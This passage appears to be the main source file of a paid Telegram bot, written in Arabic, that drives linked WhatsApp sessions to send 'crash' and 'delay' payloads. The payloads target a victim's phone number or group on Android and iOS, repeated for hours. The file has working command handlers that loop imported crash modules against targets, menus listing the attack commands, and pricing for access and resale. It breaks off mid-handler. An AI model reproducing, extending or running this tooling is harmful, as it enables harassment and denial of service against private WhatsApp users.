Process.env.NTBA_FIX_350 = 1;
const SY = require('node-telegram-bot-api');
const fs = require('fs');
const path = require('path');
const config = require('./config');
const { default: makeWASocket, useMultiFileAuthState, delay, DisconnectReason, makeCacheableSignalKeyStore } = require('@whiskeysockets/baileys');
const pino = require('pino');

console.clear();

// --- التعامل مع الأخطاء غير المتوقعة ---
process.on('uncaughtException', (err) => {
    console.error('\x1b[31m[خطأ حرج] Uncaught Exception:\x1b[0m', err);
});
process.on('unhandledRejection', (reason, promise) => {
    console.error('\x1b[31m[خطأ حرج] Unhandled Rejection:\x1b[0m', reason);
});

const LoveDir = './Love';
if (!fs.existsSync(LoveDir)) fs.mkdirSync(LoveDir);

const { spawn } = require('child_process');
const activeBots = {};
const startTime = Date.now();
const LoveLogo = config.logo;
const waSessions = {};
const unauthorized = '🚫 مش مسموح لك تستخدم الأمر ده.';

// موديولات السكربت
const SYLoves = `./SY/S7/`;
const CrashLogic = require(SYLoves + 'crashfinity');
const stickerLogic = require(SYLoves + 'StickerCrash');
const CallLogic = require(SYLoves + 'CallCrash');
const XLogic = require(SYLoves + 'Xdelay');
const IosLogic = require(SYLoves + 'IosInvisible');
const XgcLogic = require(SYLoves + 'Xgc');
const xbetainvisLogic = require(SYLoves + 'xbetainvis');
const testlogic = require(SYLoves + 'test');
const crashjamLogic = require(SYLoves + 'crashjam');
const killsystemLogic = require(SYLoves + 'killsystem');
const gcFrzLogic = require(SYLoves + 'gcFrz');

const colors = {
    reset: "\x1b[0m", gray: "\x1b[90m", blue: "\x1b[34m", green: "\x1b[32m",
    red: "\x1b[31m", magenta: "\x1b[35m", cyan: "\x1b[36m", yellow: "\x1b[33m"
};

function getRuntime() {
    const now = Date.now();
    const diff = now - startTime;
    const days = Math.floor(diff / (1000 * 60 * 60 * 24));
    const hours = Math.floor((diff / (1000 * 60 * 60)) % 24);
    const minutes = Math.floor((diff / (1000 * 60)) % 60);
    return `${days} يوم و ${hours} ساعة و ${minutes} دقيقة`;
}

function log(type, user, message) {
    const time = new Date().toLocaleTimeString('ar-EG');
    const timestamp = `${colors.gray}[${time}]${colors.reset}`;
    let typeTag = "";
    if (type === 'info') typeTag = `${colors.blue}معلومة${colors.reset}`;
    if (type === 'success') typeTag = `${colors.green}نجاح${colors.reset}`;
    if (type === 'error') typeTag = `${colors.red}خطأ${colors.reset}`;
    if (type === 'command') typeTag = `${colors.magenta}أمر${colors.reset}`;
    const userTag = user ? `${colors.cyan}${user}${colors.reset}` : "النظام";
    console.log(`${timestamp} | ${typeTag} | ${userTag} | ${message}`);
}

const getDB = () => {
    const dbPath = path.join(LoveDir, 'data.json');
    if (!fs.existsSync(dbPath)) return { tokens: [], premium: [], resellers: [] };
    try {
        const content = fs.readFileSync(dbPath);
        const parsed = JSON.parse(content);
        if (Array.isArray(parsed)) return { tokens: parsed, premium: [], resellers: [] };
        return {
            state: typeof parsed.state === 'number' ? parsed.state : 0,
            tokens: parsed.tokens || [],
            premium: parsed.premium || [],
            resellers: parsed.resellers || []
        };
    } catch (err) {
        log('error', null, 'خطأ في قراءة قاعدة البيانات: ' + err.message);
        return { tokens: [], premium: [], resellers: [] };
    }
};

const saveDB = (data) => {
    try {
        fs.writeFileSync(path.join(LoveDir, 'data.json'), JSON.stringify(data, null, 2));
    } catch (err) {
        log('error', null, 'خطأ في حفظ قاعدة البيانات: ' + err.message);
    }
};

function sendSYLove(bot, chatId) {
    bot.sendMessage(
        chatId,
        `🚫 <b>مش مسموح لك تستخدم الأمر ده.</b>\n\n` +
        `📩 اتواصل مع المطور عشان تشتري الاشتراك: ${config.S7}\n\n` +
        `💰 <b>الأسعار والخطط:</b>\n` +
        `✅ <b>اشتراك دائم (Permanent Access)</b>: 15$\n` +
        `✅ <b>حساب موزع دائم (Permanent Resell)</b>: 30$\n` +
        `✅ <b>السكربت كامل ومفتوح المصدر (100% بدون تشفير)</b>: 100$`,
        { parse_mode: 'HTML' }
    );
}

function LoveGlobalState(userId) {
    const db = getDB();
    if (db.state === 0) return true;
    if (
        userId.toString() === config.adminId.toString() ||
        db.resellers.includes(userId.toString()) ||
        db.premium.includes(userId.toString())
    ) {
        return true;
    }
    return false;
}

// --- تجميع جلسات الواتساب ---
function GetSessionForUser(userId, chatId) {
    let db = getDB();
    const isPremium = (
        userId.toString() === config.adminId.toString() ||
        db.resellers.includes(userId.toString()) ||
        db.premium.includes(userId.toString())
    );

    let eligibleSessions = [];

    if (isPremium) {
        Object.values(waSessions).forEach(sessions => {
            if (Array.isArray(sessions)) {
                sessions.forEach(s => eligibleSessions.push(s));
            }
        });
        if (eligibleSessions.length === 0) {
            return { error: '❌ مفيش أي أرقام متصلة في السيستم بالكامل حالياً.' };
        }
        return eligibleSessions[Math.floor(Math.random() * eligibleSessions.length)];
    } else {
        if (!waSessions[chatId] || waSessions[chatId].length === 0) {
            return { error: '❌ مفيش رقم متصل، استخدم أمر /reqpair عشان تربط رقمك.' };
        }
        return waSessions[chatId][Math.floor(Math.random() * waSessions[chatId].length)];
    }
}

// --- دوال الاتصال بواتساب ---
async function StartLovingSY(chatId, number, S7) {
    const authPath = `./Love/auth/${chatId}/${number}`;
    const isNewLogin = !fs.existsSync(path.join(authPath, 'creds.json'));

    if (!fs.existsSync(authPath)) {
        fs.mkdirSync(authPath, { recursive: true });
    }

    const { state, saveCreds } = await useMultiFileAuthState(authPath);

    const SYxS7 = makeWASocket({
        logger: pino({ level: 'silent' }),
        printQRInTerminal: false,
        auth: {
            creds: state.creds,
            keys: makeCacheableSignalKeyStore(state.keys, pino({ level: "fatal" }).child({ level: "fatal" })),
        },
        browser: ['Mac OS', 'Safari', '10.15.7'],
        markOnlineOnConnect: true
    });

    if (!SYxS7.authState.creds.registered) {
        await delay(1500);
        try {
            const code = await SYxS7.requestPairingCode(number, `PHONIK2D`);
            S7.sendMessage(chatId, `╭──────「 <b>كود الربط (Pairing Code)</b> 」──────╮\n│➻ الرقم : ${number}\n│➻ الكود : <code>${code?.match(/.{1,4}/g)?.join("-") || code}</code>\n╰───────────────────────╯`, { parse_mode: 'HTML' });
        } catch (err) {
            log('error', 'WhatsApp', `خطأ أثناء طلب كود الربط: ${err.message}`);
        }
    }

    SYxS7.ev.on('creds.update', saveCreds);

    SYxS7.ev.on("connection.update", async (update) => {
        const { connection, lastDisconnect } = update;

        if (connection === 'connecting') {
            log('info', 'WhatsApp', `بيتم الاتصال بالرقم: ${number}`);
        }

        if (connection === "open") {
            log('success', 'WhatsApp', `تم الاتصال بنجاح بالرقم: ${number}`);
            if (!waSessions[chatId]) waSessions[chatId] = [];
            waSessions[chatId].push({ sock: SYxS7, num: number });
            if (isNewLogin) {
                await S7.sendMessage(chatId, `✅ <b>تم ربط الواتساب بنجاح!</b>\nالرقم: ${number}.`, { parse_mode: 'HTML' }).catch(() => {});
            }
        }
        if (connection === "close") {
            if (waSessions[chatId]) {
                waSessions[chatId] = waSessions[chatId].filter(s => s.num !== number);
            }

            let reason = lastDisconnect?.error?.output?.statusCode;
            log('error', 'WhatsApp', `اتقطع الاتصال للرقم ${number}. السبب: ${reason}`);
            if (reason === DisconnectReason.restartRequired || reason === DisconnectReason.connectionLost) {
                log('info', 'WhatsApp', `بيتم إعادة تشغيل الجلسة ومحاولة الاتصال للرقم ${number}...`);
                StartLovingSY(chatId, number, S7);
            } else if (reason === DisconnectReason.loggedOut || reason === 401) {
                log('error', 'WhatsApp', `تم تسجيل الخروج نهائياً من الرقم ${number}.`);
                await S7.sendMessage(chatId, `❌ <b>تم تسجيل الخروج من الواتساب</b>\nالرقم: ${number}\nالجلسة انتهت، ياريت تستخدم /reqpair تاني.`, { parse_mode: 'HTML' }).catch(() => {});
                const SYPaTH = `./Love/auth/${chatId}/${number}`;
                if (fs.existsSync(SYPaTH)) fs.rmSync(SYPaTH, { recursive: true, force: true });
            } else if (reason === DisconnectReason.timedOut) {
                log('error', 'WhatsApp', `انتهت مهلة الاتصال للرقم ${number}. بيتم إعادة الاتصال...`);
                StartLovingSY(chatId, number, S7);
            } else {
                await S7.sendMessage(chatId, `⚠️ <b>تم قفل الاتصال</b>\nالرقم: ${number}\nالسبب: ${reason}`, { parse_mode: 'HTML' }).catch(() => {});
            }
        }
    });
}

async function AutoLovingWithSY(S7) {
    const SYBase = './Love/auth';
    if (!fs.existsSync(SYBase)) return;
    try {
        const chatIds = fs.readdirSync(SYBase);
        for (const chatId of chatIds) {
            const chatPath = path.join(SYBase, chatId);
            if (!fs.statSync(chatPath).isDirectory()) continue;
            const numbers = fs.readdirSync(chatPath);
            for (const number of numbers) {
                const sessionPath = path.join(chatPath, number);
                if (fs.existsSync(path.join(sessionPath, 'creds.json'))) {
                    log('info', 'SYSTEM', `لقينا جلسة محفوظة للرقم ${number}، بيتم إعادة الاتصال...`);
                    await new Promise(resolve => setTimeout(resolve, 3000));
                    StartLovingSY(chatId, number, S7);
                }
            }
        }
    } catch (err) {
        log('error', 'SYSTEM', `خطأ في إعادة الاتصال التلقائي: ${err.message}`);
    }
}

async function S7Naverdead(token, errorMsg) {
    let db = getDB();
    const tokenObj = db.tokens.find(t => t.token === token);
    if (!tokenObj) return;

    const ownerId = tokenObj.owner;
    try {
        const mainBot = activeBots[config.mainToken];
        if (mainBot) {
            await mainBot.sendMessage(
                ownerId,
                `❌ <b>مشكلة في التوكن</b>\n\n` +
                `توكن البوت بتاعك مش شغال أو فيه مشكلة.\n` +
                `السبب: <code>${errorMsg}</code>\n\n` +
                `تم حذف التوكن تلقائياً.`,
                { parse_mode: 'HTML' }
            );
        }
    } catch (e) {
        log('error', 'SYSTEM', 'فشل إرسال إشعار لصاحب التوكن');
    }

    db.tokens = db.tokens.filter(t => t.token !== token);
    saveDB(db);

    if (activeBots[token]) {
        try {
            await activeBots[token].stopPolling();
        } catch {}
        delete activeBots[token];
    }

    log('info', 'SYSTEM', `تم حذف التوكن المعطل تلقائياً: ${token.substring(0, 10)}...`);
}

function GetSYLoVe(love) {
    const db = getDB();
    if (love.toString() === config.adminId.toString()) return 'المالك الأساسي (Owner)';
    if (db.resellers.includes(love.toString())) return 'موزع (Reseller)';
    if (db.premium.includes(love.toString())) return 'عضو مميز (Premium)';
    return 'مستخدم عادي (Free User)';
}

function MainSYLoVe(name, uptime, love) {
    const status = GetSYLoVe(love);
    return `┌──────┤ ${config.bot} ├──────┐\n│➻ الاسم: ${name}\n│➻ الرتبة: ${status}\n│➻ مدة التشغيل: ${uptime}\n└──────────────────────┘`;
}

function BvgSYLoVe(cleanTarget) {
    return `┏━━━━━━〣 <b>إشعار تشغيل</b> 〣━━━━━━━┓\n┃ ياريت تنتظر ثواني...\n┃ جاري تنفيذ وإرسال الأمر للبوت حالياً \n┃ الهدف : ${cleanTarget}\n┗━━━━━━━━━━━━━━━━━━━━━━━━━━━┛`;
}

// ==================== تشغيل البوت ====================
function startSYloveBot(token) {
    try {
        const S7 = new SY(token, { polling: true });
        S7.getMe().then((botInfo) => {
            activeBots[token] = S7;
            log('success', null, `البوت اشتغل: ${botInfo.first_name} (@${botInfo.username})`);
            if (token === config.mainToken) {
                log('info', 'SYSTEM', 'جاري فحص جلسات الواتساب المحفوظة...');
                AutoLovingWithSY(S7);
            }
        }).catch(async (err) => {
            log('error', null, `فشل الاتصال بالتوكن: ${token.substring(0, 10)}... الخطأ: ${err.message}`);
            if (err.message.includes('404') || err.message.includes('401') || err.message.includes('Unauthorized')) {
                await S7Naverdead(token, err.message);
            }
        });

        S7.on('polling_error', (error) => {
            if (error.code !== 'EFATAL') return;
            log('error', 'POLLING', error.message);
        });

        function SYLoVe(commands, callback) {
            if (!Array.isArray(commands)) commands = [commands];
            S7.on('message', (msg) => {
                if (!msg.text) return;
                const cmd = msg.text.trim().split(' ')[0].slice(1);
                if (commands.includes(cmd)) {
                    try {
                        const name = msg.from.first_name || msg.from.username || "غير معروف";
                        log('command', name, msg.text);
                        callback(msg);
                    } catch (err) {
                        log('error', 'COMMAND_EXEC', err.message);
                        S7.sendMessage(msg.chat.id, '❌ حصل خطأ داخلي أثناء تنفيذ الأمر.');
                    }
                }
            });
        }

        // ==================== الأوامر ====================

        // --- البداية والقائمة الرئيسية ---
        SYLoVe(['start', 'menu'], (msg) => {
            const chatId = msg.chat.id;
            const name = msg.from.username ? `@${msg.from.username}` : msg.from.first_name;
            const uptime = getRuntime();

            const userFile = path.join(LoveDir, 'user.json');
            let users = [];
            if (fs.existsSync(userFile)) users = JSON.parse(fs.readFileSync(userFile));

            const userExists = users.find(u => u.id === chatId);
            if (!userExists) {
                users.push({ id: chatId, name: name, date: new Date().toLocaleString('ar-EG') });
                fs.writeFileSync(userFile, JSON.stringify(users, null, 2));
            }
            const love = msg.from.id.toString();

            const captionText = MainSYLoVe(name, uptime, love) + `\n┌──────┤ اختار من القوائم تحت ├──────┐\n└────────────────────────┘`;

            const menuButtons = {
                reply_markup: {
                    inline_keyboard: [
                        [{ text: '⚡ قائمة البجات', callback_data: 'bug_menu' }, { text: '🛠️ الأوامر العامة', callback_data: 'misc_menu' }],
                        [{ text: '📢 القناة الرسمية', url: `${config.channel}` }],
                        [{ text: '👥 جروب الدعم', url: `${config.group}` }]
                    ]
                }
            };

            S7.sendPhoto(chatId, LoveLogo, {
                caption: captionText,
                ...menuButtons
            }).catch(() => {
                S7.sendMessage(chatId, captionText, menuButtons);
            });
        });

        // ==================== أزرار التحكم (CALLBACK QUERY) ====================
        S7.on('callback_query', async (query) => {
            const chatId = query.message.chat.id;
            const messageId = query.message.message_id;
            const data = query.data;
            const name = query.from.username ? `@${query.from.username}` : query.from.first_name;
            const uptime = getRuntime();
            const userId = query.from.id.toString();

            if (!LoveGlobalState(userId)) {
                await S7.answerCallbackQuery(query.id, { text: '⛔ مش مسموح لك تستخدم البوت!', show_alert: true });
                return sendSYLove(S7, chatId);
            }

            // القائمة الرئيسية
            if (data === 'main_menu') {
                const mainText = MainSYLoVe(name, uptime, userId) + `\n┌──────┤ اختار من القوائم تحت ├──────┐\n└────────────────────────┘`;

                await S7.editMessageCaption(mainText, {
                    chat_id: chatId,
                    message_id: messageId,
                    reply_markup: {
                        inline_keyboard: [
                            [{ text: '⚡ قائمة البجات', callback_data: 'bug_menu' }, { text: '🛠️ الأوامر العامة', callback_data: 'misc_menu' }],
                            [{ text: '📢 القناة الرسمية', url: `${config.channel}` }],
                            [{ text: '👥 جروب الدعم', url: `${config.group}` }]
                        ]
                    }
                });
            }

            // قائمة البجات
            else if (data === 'bug_menu') {
                const bugText = MainSYLoVe(name, uptime, userId) + `\n┌──────┤ قائمة أقسام البجات ├──────┐\n│ اختار النظام اللي محتاجه:\n└──────────────────────┘`;

                await S7.editMessageCaption(bugText, {
                    chat_id: chatId,
                    message_id: messageId,
                    reply_markup: {
                        inline_keyboard: [
                            [{ text: '🤖 بجات أندرويد', callback_data: 'android_menu' }],
                            [{ text: '🍏 بجات آيفون (iOS)', callback_data: 'ios_menu' }],
                            [{ text: '👥 بجات الجروبات', callback_data: 'group_menu' }],
                            [{ text: '🔙 رجوع للقائمة الرئيسية', callback_data: 'main_menu' }]
                        ]
                    }
                });
            }

            // قائمة أندرويد
            else if (data === 'android_menu') {
                const androidText = MainSYLoVe(name, uptime, userId) + `\n┌──────┤ أوامر بجات الأندرويد ├──────┐\n│➻ /crashjam [الرقم] [الساعات]\n│➻ /trashsystem [الرقم] [الساعات]\n│➻ /crashdroid [الرقم] [الساعات]\n│➻ /killsystem [الرقم] [الساعات]\n│➻ /forceblock [الرقم] [العدد]\n│➻ /xbetainvis [الرقم]\n│➻ /delaymaker [الرقم] [الساعات]\n│➻ /delayxceed [الرقم] [الساعات]\n│➻ /absolutedelay [الرقم] [الساعات]\n│➻ /xdelayinvis [الرقم] [الساعات]\n│➻ /nullfinity [الرقم] [الساعات]\n│➻ /crashfinity [الرقم]\n└──────────────────────┘`;

                await S7.editMessageCaption(androidText, {
                    chat_id: chatId,
                    message_id: messageId,
                    reply_markup: {
                        inline_keyboard: [
                            [{ text: '◀️ رجوع لقائمة البجات', callback_data: 'bug_menu' }]
                        ]
                    }
                });
            }

            // قائمة آيفون
            else if (data === 'ios_menu') {
                const iosText = MainSYLoVe(name, uptime, userId) + `\n┌──────┤ أوامر بجات iOS ├──────┐\n│➻ /hidenseek [الرقم] [الساعات]\n│➻ /iosinvisible [الرقم] [الساعات]\n│➻ /iosvisible [الرقم] [الساعات]\n└──────────────────────┘`;

                await S7.editMessageCaption(iosText, {
                    chat_id: chatId,
                    message_id: messageId,
                    reply_markup: {
                        inline_keyboard: [
                            [{ text: '◀️ رجوع لقائمة البجات', callback_data: 'bug_menu' }]
                        ]
                    }
                });
            }

            // قائمة الجروبات
            else if (data === 'group_menu') {
                const groupText = MainSYLoVe(name, uptime, userId) + `\n┌──────┤ أوامر بجات الجروبات ├──────┐\n│➻ /trashsysgp [آيدي_الجروب] [الساعات]\n│➻ /xgroup [آيدي_الجروب] [الساعات]\n│➻ /killgc [آيدي_الجروب] [الساعات]\n│➻ /groupfriz [آيدي_الجروب] [الساعات]\n│➻ /groupui [آيدي_الجروب] [الساعات]\n│➻ /nullgc [آيدي_الجروب] [الساعات]\n│➻ /groupfinity [آيدي_الجروب] [الساعات]\n│➻ /autoclosegc [آيدي_الجروب] [الساعات]\n│➻ /groupmix [آيدي_الجروب] [الساعات]\n│➻ /forcegroup [آيدي_الجروب] [العدد]\n│➻ /listgc\n│➻ /groupid [لينك_الجروب]\n└──────────────────────┘`;

                await S7.editMessageCaption(groupText, {
                    chat_id: chatId,
                    message_id: messageId,
                    reply_markup: {
                        inline_keyboard: [
                            [{ text: '◀️ رجوع لقائمة البجات', callback_data: 'bug_menu' }]
                        ]
                    }
                });
            }

            // قائمة الأوامر العامة
            else if (data === 'misc_menu') {
                const miscText = MainSYLoVe(name, uptime, userId) + `\n┌──────┤ الأوامر العامة والإدارة ├──────┐\n│➻ /reqpair [الرقم]\n│➻ /delpair [الرقم]\n│➻ /addprem [الأيدي]\n│➻ /delprem [الأيدي]\n│➻ /addresell [الأيدي]\n│➻ /delresell [الأيدي]\n│➻ /addtoken [التوكن]\n│➻ /deltoken [التوكن]\n│➻ /listprem\n│➻ /listresell\n│➻ /listuser\n│➻ /mytoken\n│➻ /state [0|1]\n│➻ /broadcast [الرسالة]\n└──────────────────────┘`;

                await S7.editMessageCaption(miscText, {
                    chat_id: chatId,
                    message_id: messageId,
                    reply_markup: {
                        inline_keyboard: [
                            [{ text: '◀️ رجوع للقائمة الرئيسية', callback_data: 'main_menu' }]
                        ]
                    }
                });
            }

            await S7.answerCallbackQuery(query.id);
        });

        // ==================== أوامر بجات أندرويد ====================

        SYLoVe('xbetainvis', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const targetNum = args[1];

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (!targetNum) return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /xbetainvis +2010xxxxxxx`);

            const cleanTarget = targetNum.replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل xbetainvis على الرقم: ${cleanTarget}`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                await xbetainvisLogic.xbetainvis(client, targetJid);
            } catch (err) {
                log('error', 'xbetainvis', err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe(['delaymaker', 'absolutedelay', 'forceblock'], async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const cmd = args[0].slice(1);

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (args.length < 3) {
                return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /${cmd} +2010xxxxxxx 1`);
            }

            const cleanTarget = args[1].replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل ${cmd} على الرقم: ${cleanTarget}`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                const delayFn = ms => new Promise(res => setTimeout(res, ms));

                if (args[2] === 'only') {
                    const count = parseInt(args[3]);
                    if (!count || count <= 0) return S7.sendMessage(chatId, '❌ اكتب عدد مرات صالح.');
                    for (let i = 0; i < count; i++) {
                        await CallLogic.CallCrash(client, targetJid);
                        await delayFn(2000);
                    }
                } else {
                    const hours = parseInt(args[2]);
                    if (!hours || hours <= 0) return S7.sendMessage(chatId, '❌ اكتب مدة ساعات صالحة.');
                    const endTime = Date.now() + hours * 60 * 60 * 1000;
                    while (Date.now() < endTime) {
                        await CallLogic.CallCrash(client, targetJid);
                        await delayFn(2000);
                    }
                }
            } catch (err) {
                log('error', cmd, err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe('xdelayinvis', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (args.length < 3) {
                return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /xdelayinvis +2010xxxxxxx 1`);
            }

            const cleanTarget = args[1].replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل xdelayinvis على الرقم: ${cleanTarget}`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                const delayFn = ms => new Promise(res => setTimeout(res, ms));

                if (args[2] === 'only') {
                    const count = parseInt(args[3]);
                    if (!count || count <= 0) return S7.sendMessage(chatId, '❌ اكتب عدد مرات صالح.');
                    for (let i = 0; i < count; i++) {
                        await XLogic.Xdelay(client, targetJid);
                        await delayFn(500);
                    }
                } else {
                    const hours = parseInt(args[2]);
                    if (!hours || hours <= 0) return S7.sendMessage(chatId, '❌ اكتب مدة ساعات صالحة.');
                    const endTime = Date.now() + hours * 60 * 60 * 1000;
                    while (Date.now() < endTime) {
                        await XLogic.Xdelay(client, targetJid);
                        await delayFn(500);
                    }
                }
            } catch (err) {
                log('error', 'xdelayinvis', err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe('crashfinity', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const targetNum = args[1];

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (!targetNum) return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /crashfinity +2010xxxxxxx`);

            const cleanTarget = targetNum.replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل crashfinity على الرقم: ${cleanTarget}`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                if (typeof CrashLogic.crashfinity === 'function') {
                    await CrashLogic.crashfinity(client, targetJid);
                } else throw new Error('الدالة مش موجودة');
            } catch (err) {
                log('error', 'crashfinity', err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe('crashdroid', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (args.length < 3) {
                return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /crashdroid +2010xxxxxxx 1`);
            }

            const cleanTarget = args[1].replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل crashdroid على الرقم: ${cleanTarget}`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                const delayFn = ms => new Promise(res => setTimeout(res, ms));

                if (args[2] === 'only') {
                    const count = parseInt(args[3]);
                    if (!count || count <= 0) return S7.sendMessage(chatId, '❌ اكتب عدد مرات صالح.');
                    for (let i = 0; i < count; i++) {
                        await CallLogic.CallCrash(client, targetJid);
                        await delayFn(2000);
                    }
                } else {
                    const hours = parseInt(args[2]);
                    if (!hours || hours <= 0) return S7.sendMessage(chatId, '❌ اكتب مدة ساعات صالحة.');
                    const endTime = Date.now() + hours * 60 * 60 * 1000;
                    while (Date.now() < endTime) {
                        await CallLogic.CallCrash(client, targetJid);
                        await delayFn(2000);
                    }
                }
            } catch (err) {
                log('error', 'crashdroid', err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe('killsystem', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const targetNum = args[1];

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (!targetNum) return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /killsystem +2010xxxxxxx`);

            const cleanTarget = targetNum.replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل killsystem على الرقم: ${cleanTarget}`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                await killsystemLogic.killsystem(client, targetJid);
            } catch (err) {
                log('error', 'killsystem', err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe('delayxceed', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (args.length < 3) {
                return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /delayxceed +2010xxxxxxx 1`);
            }

            const cleanTarget = args[1].replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل delayxceed على الرقم: ${cleanTarget}`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                const delayFn = ms => new Promise(res => setTimeout(res, ms));

                if (args[2] === 'only') {
                    const count = parseInt(args[3]);
                    if (!count || count <= 0) return S7.sendMessage(chatId, '❌ اكتب عدد مرات صالح.');
                    for (let i = 0; i < count; i++) {
                        await XLogic.Xdelay(client, targetJid);
                        await delayFn(500);
                    }
                } else {
                    const hours = parseInt(args[2]);
                    if (!hours || hours <= 0) return S7.sendMessage(chatId, '❌ اكتب مدة ساعات صالحة.');
                    const endTime = Date.now() + hours * 60 * 60 * 1000;
                    while (Date.now() < endTime) {
                        await XLogic.Xdelay(client, targetJid);
                        await delayFn(500);
                    }
                }
            } catch (err) {
                log('error', 'delayxceed', err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe('nullfinity', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const targetNum = args[1];

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (!targetNum) return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /nullfinity +2010xxxxxxx`);

            const cleanTarget = targetNum.replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل nullfinity على الرقم: ${cleanTarget}`);
